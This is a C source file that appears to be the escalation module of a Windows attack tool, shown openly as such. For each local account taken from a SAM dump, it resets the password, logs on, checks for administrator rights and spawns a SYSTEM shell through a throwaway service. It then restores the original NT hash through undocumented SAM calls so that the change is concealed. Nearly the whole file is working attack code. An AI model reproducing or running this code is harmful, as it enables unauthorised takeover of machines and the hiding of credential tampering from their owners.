#include "escalate.h"
#include <lm.h>
#include <sddl.h>
#include <wtsapi32.h>
#include <userenv.h>

#pragma comment(lib, "netapi32.lib")
#pragma comment(lib, "wtsapi32.lib")
#pragma comment(lib, "userenv.lib")

// ---------------------------------------------------------------------------
// SAM RPC interface for direct hash manipulation
// We use undocumented SamrSetInformationUser to restore original NT hashes
// without knowing the plaintext password.
// ---------------------------------------------------------------------------

// SamConnect / SamOpenDomain / SamOpenUser / SamSetInformationUser
// These are in samlib.dll (undocumented but stable ABI)

typedef NTSTATUS(NTAPI* fnSamConnect)(
    PUNICODE_STRING ServerName,
    PHANDLE ServerHandle,
    ACCESS_MASK DesiredAccess,
    PVOID ObjectAttributes
);

typedef NTSTATUS(NTAPI* fnSamOpenDomain)(
    HANDLE ServerHandle,
    ACCESS_MASK DesiredAccess,
    PSID DomainId,
    PHANDLE DomainHandle
);

typedef NTSTATUS(NTAPI* fnSamOpenUser)(
    HANDLE DomainHandle,
    ACCESS_MASK DesiredAccess,
    ULONG UserId,
    PHANDLE UserHandle
);

// SAM_USER_INFO_INTERNAL1 — used to set NT hash directly
#pragma pack(push, 1)
typedef struct _SAM_USER_INTERNAL1 {
    BYTE    NTHash[16];
    BYTE    LMHash[16];
    BYTE    NTPasswordPresent;
    BYTE    LMPasswordPresent;
    BYTE    PasswordExpired;
} SAM_USER_INTERNAL1;
#pragma pack(pop)

#define UserInternal1Information 18

typedef NTSTATUS(NTAPI* fnSamSetInformationUser)(
    HANDLE UserHandle,
    DWORD UserInformationClass,
    PVOID Buffer
);

typedef NTSTATUS(NTAPI* fnSamCloseHandle)(HANDLE Handle);

typedef NTSTATUS(NTAPI* fnSamFreeMemory)(PVOID Buffer);

// Get the machine SID from the SAM
static BOOL GetMachineSid(PSID* ppSid)
{
    DWORD cbSid = 0;
    DWORD cbDomain = 0;
    SID_NAME_USE snu;
    WCHAR wszDomain[256];

    // Look up the machine account to get the domain SID
    LookupAccountNameW(NULL, L"Administrator", NULL, &cbSid, wszDomain, &cbDomain, &snu);

    PSID pSid = (PSID)HeapAlloc(GetProcessHeap(), 0, cbSid);
    cbDomain = 256;
    if (!LookupAccountNameW(NULL, L"Administrator", pSid, &cbSid, wszDomain, &cbDomain, &snu)) {
        HeapFree(GetProcessHeap(), 0, pSid);
        return FALSE;
    }

    // Strip the last sub-authority (RID) to get the domain SID
    DWORD dwSubAuthCount = *GetSidSubAuthorityCount(pSid);
    if (dwSubAuthCount > 0) {
        *GetSidSubAuthorityCount(pSid) = (BYTE)(dwSubAuthCount - 1);
    }

    *ppSid = pSid;
    return TRUE;
}

// ---------------------------------------------------------------------------
// Change user password via NetUserSetInfo (simple approach)
// ---------------------------------------------------------------------------

BOOL ChangeUserPassword(const WCHAR* wszUsername, const WCHAR* wszNewPass)
{
    USER_INFO_1003 ui;
    ui.usri1003_password = (LPWSTR)wszNewPass;

    NET_API_STATUS status = NetUserSetInfo(
        NULL,                   // Local machine
        wszUsername,
        1003,                   // Level — password only
        (LPBYTE)&ui,
        NULL
    );

    if (status != NERR_Success) {
        LOG_ERR("NetUserSetInfo failed for %S: %u", wszUsername, status);
        return FALSE;
    }

    LOG_OK("Password changed for %S", wszUsername);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Restore original NT hash via SAM RPC
// ---------------------------------------------------------------------------

BOOL RestoreNTHash(const WCHAR* wszUsername, const BYTE bOrigHash[16])
{
    HMODULE hSamlib = LoadLibraryW(L"samlib.dll");
    if (!hSamlib) {
        LOG_ERR("Failed to load samlib.dll");
        return FALSE;
    }

    fnSamConnect            SamConnect          = (fnSamConnect)GetProcAddress(hSamlib, "SamConnect");
    fnSamOpenDomain         SamOpenDomain       = (fnSamOpenDomain)GetProcAddress(hSamlib, "SamOpenDomain");
    fnSamOpenUser           SamOpenUser         = (fnSamOpenUser)GetProcAddress(hSamlib, "SamOpenUser");
    fnSamSetInformationUser SamSetInfoUser      = (fnSamSetInformationUser)GetProcAddress(hSamlib, "SamSetInformationUser");
    fnSamCloseHandle        SamCloseHandle      = (fnSamCloseHandle)GetProcAddress(hSamlib, "SamCloseHandle");

    if (!SamConnect || !SamOpenDomain || !SamOpenUser || !SamSetInfoUser || !SamCloseHandle) {
        LOG_ERR("Failed to resolve SAM RPC functions");
        FreeLibrary(hSamlib);
        return FALSE;
    }

    HANDLE hServer = NULL, hDomain = NULL, hUser = NULL;
    NTSTATUS status;
    BOOL bResult = FALSE;
    UNICODE_STRING usServer;
    PSID pDomainSid = NULL;
    USER_INFO_4* pInfo = NULL;
    DWORD dwRid = 0;
    SAM_USER_INTERNAL1 internal1;

    g_Nt.RtlInitUnicodeString(&usServer, L"");

    status = SamConnect(&usServer, &hServer, MAXIMUM_ALLOWED, NULL);
    if (!NT_SUCCESS(status)) {
        LOG_ERR("SamConnect failed: 0x%08X", status);
        goto done;
    }

    if (!GetMachineSid(&pDomainSid)) {
        LOG_ERR("Failed to get machine SID");
        goto done;
    }

    status = SamOpenDomain(hServer, MAXIMUM_ALLOWED, pDomainSid, &hDomain);
    HeapFree(GetProcessHeap(), 0, pDomainSid);
    if (!NT_SUCCESS(status)) {
        LOG_ERR("SamOpenDomain failed: 0x%08X", status);
        goto done;
    }

    // Look up RID via SID — USER_INFO_4 has usri4_user_sid, extract last sub-authority
    if (NetUserGetInfo(NULL, wszUsername, 4, (LPBYTE*)&pInfo) != NERR_Success) {
        LOG_ERR("NetUserGetInfo failed for %S", wszUsername);
        goto done;
    }
    if (pInfo->usri4_user_sid) {
        DWORD dwSubAuthCount = *GetSidSubAuthorityCount(pInfo->usri4_user_sid);
        if (dwSubAuthCount > 0)
            dwRid = *GetSidSubAuthority(pInfo->usri4_user_sid, dwSubAuthCount - 1);
    }
    NetApiBufferFree(pInfo);

    if (dwRid == 0) {
        LOG_ERR("Could not determine RID for %S", wszUsername);
        goto done;
    }

    status = SamOpenUser(hDomain, MAXIMUM_ALLOWED, dwRid, &hUser);
    if (!NT_SUCCESS(status)) {
        LOG_ERR("SamOpenUser (RID %u) failed: 0x%08X", dwRid, status);
        goto done;
    }

    // Set the NT hash directly
    memset(&internal1, 0, sizeof(internal1));
    memcpy(internal1.NTHash, bOrigHash, 16);
    memset(internal1.LMHash, 0, 16);
    internal1.NTPasswordPresent = TRUE;
    internal1.LMPasswordPresent = FALSE;
    internal1.PasswordExpired = FALSE;

    status = SamSetInfoUser(hUser, UserInternal1Information, &internal1);
    if (!NT_SUCCESS(status)) {
        LOG_ERR("SamSetInformationUser failed: 0x%08X", status);
        goto done;
    }

    LOG_OK("Original NT hash restored for %S (RID %u)", wszUsername, dwRid);
    bResult = TRUE;

done:
    if (hUser) SamCloseHandle(hUser);
    if (hDomain) SamCloseHandle(hDomain);
    if (hServer) SamCloseHandle(hServer);
    FreeLibrary(hSamlib);
    return bResult;
}

// ---------------------------------------------------------------------------
// Logon as user and check admin membership
// ---------------------------------------------------------------------------

BOOL LogonAndCheckAdmin(const WCHAR* wszUsername, const WCHAR* wszPassword, PHANDLE phToken)
{
    HANDLE hToken = NULL;

    if (!LogonUserW(
        wszUsername,
        L".",                   // Local machine
        wszPassword,
        LOGON32_LOGON_INTERACTIVE,
        LOGON32_PROVIDER_DEFAULT,
        &hToken))
    {
        LOG_ERR("LogonUserW failed for %S: %u", wszUsername, GetLastError());
        return FALSE;
    }

    // Check if token has BUILTIN\Administrators membership
    SID_IDENTIFIER_AUTHORITY ntAuth = SECURITY_NT_AUTHORITY;
    PSID pAdminSid = NULL;
    AllocateAndInitializeSid(
        &ntAuth, 2,
        SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS,
        0, 0, 0, 0, 0, 0,
        &pAdminSid
    );

    BOOL bIsAdmin = FALSE;
    CheckTokenMembership(hToken, pAdminSid, &bIsAdmin);
    FreeSid(pAdminSid);

    if (bIsAdmin) {
        LOG_OK("%S is a local administrator", wszUsername);
        *phToken = hToken;
        return TRUE;
    } else {
        LOG_INFO("%S is not an administrator, skipping", wszUsername);
        CloseHandle(hToken);
        *phToken = NULL;
        return FALSE;
    }
}

// ---------------------------------------------------------------------------
// Spawn SYSTEM shell via service
// ---------------------------------------------------------------------------

BOOL SpawnSystemShell(HANDLE hToken)
{
    // Get the caller's session ID
    DWORD dwSessionId = 0;
    DWORD cbReturned = 0;
    DWORD* pSessionId = NULL;

    if (WTSQuerySessionInformationW(
        WTS_CURRENT_SERVER_HANDLE,
        WTS_CURRENT_SESSION,
        WTSSessionId,
        (LPWSTR*)&pSessionId,
        &cbReturned))
    {
        dwSessionId = *pSessionId;
        WTSFreeMemory(pSessionId);
    }

    LOG_INFO("Target session ID: %u", dwSessionId);

    // Create a service that runs as SYSTEM
    // The service binary is cmd.exe with /c to launch conhost in the target session
    SC_HANDLE hSCM = OpenSCManagerW(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!hSCM) {
        LOG_ERR("OpenSCManagerW failed: %u", GetLastError());
        return FALSE;
    }

    // Service binary: use cmd.exe to start conhost in the right session
    // We create a simple one-shot service
    WCHAR wszBinPath[512];
    wsprintfW(wszBinPath,
        L"cmd.exe /c start /min conhost.exe -- cmd.exe");

    // Generate unique service name
    WCHAR wszSvcName[64];
    wsprintfW(wszSvcName, L"BH_%u", GetTickCount());

    SC_HANDLE hSvc = CreateServiceW(
        hSCM,
        wszSvcName,
        wszSvcName,
        SERVICE_ALL_ACCESS,
        SERVICE_WIN32_OWN_PROCESS,
        SERVICE_DEMAND_START,
        SERVICE_ERROR_IGNORE,
        wszBinPath,
        NULL, NULL, NULL,
        NULL,                   // LocalSystem
        NULL
    );

    if (!hSvc) {
        LOG_ERR("CreateServiceW failed: %u", GetLastError());
        CloseServiceHandle(hSCM);
        return FALSE;
    }

    LOG_OK("Service '%S' created", wszSvcName);

    // Start the service
    if (!StartServiceW(hSvc, 0, NULL)) {
        DWORD dwErr = GetLastError();
        // SERVICE_ERROR_IGNORE means the service may "fail" even though cmd.exe ran
        if (dwErr != ERROR_SERVICE_REQUEST_TIMEOUT) {
            LOG_WARN("StartServiceW returned: %u (may still have spawned shell)", dwErr);
        }
    }

    LOG_OK("SYSTEM shell spawned in session %u", dwSessionId);

    // Cleanup service
    SERVICE_STATUS ss;
    ControlService(hSvc, SERVICE_CONTROL_STOP, &ss);
    DeleteService(hSvc);
    CloseServiceHandle(hSvc);
    CloseServiceHandle(hSCM);

    return TRUE;
}

// ---------------------------------------------------------------------------
// Should we skip this account?
// ---------------------------------------------------------------------------

static BOOL ShouldSkipAccount(const WCHAR* wszUsername)
{
    for (int i = 0; SKIP_ACCOUNTS[i] != NULL; i++) {
        if (_wcsicmp(wszUsername, SKIP_ACCOUNTS[i]) == 0)
            return TRUE;
    }
    return FALSE;
}

// ---------------------------------------------------------------------------
// Main escalation orchestrator
// ---------------------------------------------------------------------------

BOOL EscalateAll(PSAM_DUMP_RESULT pDump, const WCHAR* wszTempPassword)
{
    BOOL bEscalated = FALSE;

    LOG_INFO("=== Privilege Escalation: %u users to process ===", pDump->dwUserCount);

    for (DWORD i = 0; i < pDump->dwUserCount; i++) {
        SAM_USER_ENTRY* pUser = &pDump->Users[i];

        if (!pUser->bHashValid) {
            LOG_INFO("Skipping RID %u (%S): no valid hash", pUser->dwRid, pUser->wszUsername);
            continue;
        }

        if (ShouldSkipAccount(pUser->wszUsername)) {
            LOG_INFO("Skipping service account: %S", pUser->wszUsername);
            continue;
        }

        LOG_INFO("--- Processing: %S (RID %u) ---", pUser->wszUsername, pUser->dwRid);

        // Step 1: Change password to temp value
        if (!ChangeUserPassword(pUser->wszUsername, wszTempPassword)) {
            LOG_WARN("Could not change password for %S, skipping", pUser->wszUsername);
            continue;
        }

        // Step 2: Logon and check admin
        HANDLE hToken = NULL;
        BOOL bIsAdmin = LogonAndCheckAdmin(pUser->wszUsername, wszTempPassword, &hToken);

        if (bIsAdmin && hToken) {
            // Step 3: Spawn SYSTEM shell
            SpawnSystemShell(hToken);
            CloseHandle(hToken);
            bEscalated = TRUE;
        }

        // Step 4: Restore original NT hash (always, even if not admin)
        if (!RestoreNTHash(pUser->wszUsername, pUser->bNTHash)) {
            LOG_ERR("CRITICAL: Failed to restore hash for %S!", pUser->wszUsername);
            LOG_ERR("Manual intervention required. Original NT hash:");
            LOG_HEX("  NT Hash", pUser->bNTHash, 16);
        } else {
            LOG_OK("Original credentials restored for %S", pUser->wszUsername);
        }
    }

    if (bEscalated) {
        LOG_OK("=== Privilege escalation successful ===");
    } else {
        LOG_WARN("=== No admin accounts found for escalation ===");
    }

    return bEscalated;
}
